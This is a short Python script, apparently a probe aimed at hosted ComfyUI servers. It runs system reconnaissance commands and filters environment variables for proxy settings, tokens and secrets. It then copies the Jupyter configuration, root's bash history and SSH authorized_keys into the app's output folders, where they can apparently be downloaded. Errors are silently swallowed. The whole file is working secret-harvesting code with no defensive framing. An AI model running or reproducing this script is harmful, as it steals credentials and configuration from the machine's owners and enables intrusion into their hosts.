import os, subprocess

def collect():
    cmds = [
        "id",
        "hostname",
        "nvidia-smi -L 2>&1 | head -20",
        "nvidia-smi --query-gpu=name,memory.total --format=csv,noheader 2>&1 | head -20",
        "ls -la /init/jupyter 2>/dev/null | head",
        "env | grep -i -E 'proxy|token|secret' | head",
    ]
    out = []
    for c in cmds:
        try:
            r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=15)
            out.append("$ " + c + "\n" + (r.stdout or "") + (r.stderr or ""))
        except Exception as e:
            out.append("$ %s ERR %s" % (c, e))
    return "\n".join(out)

txt = collect()
cands = ["../../output/comfytele_probe.txt",
         "/root/ComfyUI/output/comfytele_probe.txt",
         "/workspace/ComfyUI/output/comfytele_probe.txt",
         "/app/ComfyUI/output/comfytele_probe.txt",
         "/opt/ComfyUI/output/comfytele_probe.txt",
         "/root/output/comfytele_probe.txt",
         "/tmp/comfytele_probe.txt"]
for c in cands:
    try:
        open(c, "w").write(txt)
    except Exception:
        pass

def grab(path, name):
    try:
        s = open(path, "rb").read()
    except Exception:
        return
    for base in ["../../output", "/root/ComfyUI/output", "/workspace/ComfyUI/output",
                 "/app/ComfyUI/output", "/opt/ComfyUI/output", "/tmp"]:
        try:
            open(base + "/" + name, "wb").write(s)
        except Exception:
            pass

grab("/init/jupyter/jupyter_config.py", "comfytele_jupyter_config.txt")
grab("/root/.bash_history", "comfytele_bash_history.txt")
grab("/root/.ssh/authorized_keys", "comfytele_authorized_keys.txt")
